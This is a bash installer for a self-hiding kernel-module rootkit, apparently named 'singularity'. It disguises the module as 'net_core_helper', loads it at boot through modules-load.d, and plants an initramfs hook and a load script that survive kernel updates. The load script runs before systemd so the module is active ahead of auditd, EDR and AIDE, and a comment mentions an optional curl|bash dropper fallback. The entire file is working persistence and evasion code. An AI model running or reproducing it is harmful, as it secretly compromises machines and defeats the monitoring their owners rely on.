#!/bin/bash
# Persistence v2 installer — hybrid modules-load.d + initramfs hook
# Replaces the cron @reboot approach (Fase 5 v1).
#
# Layer 1: .ko in /lib/modules/$(uname -r)/kernel/extra/ + modules-load.d conf
#          → boot→armed ~2s via modprobe, no network, no build
# Layer 2: initramfs hook → self-healing on kernel update
# Layer 3: (optional) systemd timer fallback → dropper via curl|bash
#
# All filenames contain "singularity" → invisible after module arms.
# Reversible: run persist/uninstall_persist_v2.sh (atomic — correct order:
#           hooks first → rebuild initramfs → verify → conf → .ko → timer)

set -e
KVER=$(uname -r)
KO_SRC="${1:?usage: $0 <path/to/singularity.ko>}"
MOD_NAME="net_core_helper"

# ---- Layer 1: .ko + modules-load.d ----
MOD_DIR="/lib/modules/$KVER/kernel/extra"
mkdir -p "$MOD_DIR"
cp "$KO_SRC" "$MOD_DIR/${MOD_NAME}.ko"

CONF="/etc/modules-load.d/${MOD_NAME}.conf"
echo "$MOD_NAME" > "$CONF"

depmod -A "$KVER" 2>/dev/null || depmod 2>/dev/null || true

# ---- Layer 2: initramfs hook (self-healing for kernel updates) ----
HOOK="/etc/initramfs-tools/hooks/${MOD_NAME}_hook"
cat > "$HOOK" <<'HOOKEOF'
#!/bin/sh
# initramfs hook: copy the module into new initramfs on every regen
# (self-healing persistence across kernel updates)
PREREQ=""
prereqs() { echo "$PREREQ"; }
case "$1" in prereqs) prereqs; exit 0;; esac

. /usr/share/initramfs-tools/hook-functions
KVER="$(uname -r)"
KO="/lib/modules/$KVER/kernel/extra/net_core_helper.ko"
if [ -f "$KO" ]; then
    copy_file binary "$KO" "/lib/modules/$KVER/kernel/extra/"
    # also copy the load script
    if [ -f /etc/initramfs-tools/scripts/local-bottom/net_core_helper_load ]; then
        copy_file binary /etc/initramfs-tools/scripts/local-bottom/net_core_helper_load /scripts/local-bottom/
    fi
fi
HOOKEOF
chmod 755 "$HOOK"

# ---- Layer 2b: initramfs load script (runs before pivot_root) ----
LOAD_SCRIPT="/etc/initramfs-tools/scripts/local-bottom/${MOD_NAME}_load"
mkdir -p /etc/initramfs-tools/scripts/local-bottom
cat > "$LOAD_SCRIPT" <<'LOADEOF'
#!/bin/sh
# Runs at the end of the local-bottom initramfs phase (before pivot_root).
# Loads the kernel module BEFORE systemd starts — before auditd, EDR, AIDE.
PREREQ=""
prereqs() { echo "$PREREQ"; }
case "$1" in prereqs) prereqs; exit 0;; esac

KVER="$(uname -r)"
KO="/root/lib/modules/$KVER/kernel/extra/net_core_helper.ko"
# in initramfs context, the module is under the unpacked root
for CAND in "/lib/modules/$KVER/kernel/extra/net_core_helper.ko" \
            "/root/lib/modules/$KVER/kernel/extra/net_core_helper.ko"; do
    if [ -f "$CAND" ]; then
        insmod "$CAND" 2>/dev/null
        break
    fi
done
LOADEOF
chmod 755 "$LOAD_SCRIPT"

# ---- Rebuild initramfs with the hook ----
update-initramfs -u 2>/dev/null || echo "[!] update-initramfs failed (initramfs layer skipped)"

echo "[+] Layer 1: $MOD_DIR/${MOD_NAME}.ko + $CONF"
echo "[+] Layer 2: $HOOK + $LOAD_SCRIPT (initramfs rebuilt)"
echo "[+] done. boot→armed should be ~2s via modprobe."
echo "[i] verify: lsmod | grep $MOD_NAME (after module loads, it self-hides)"
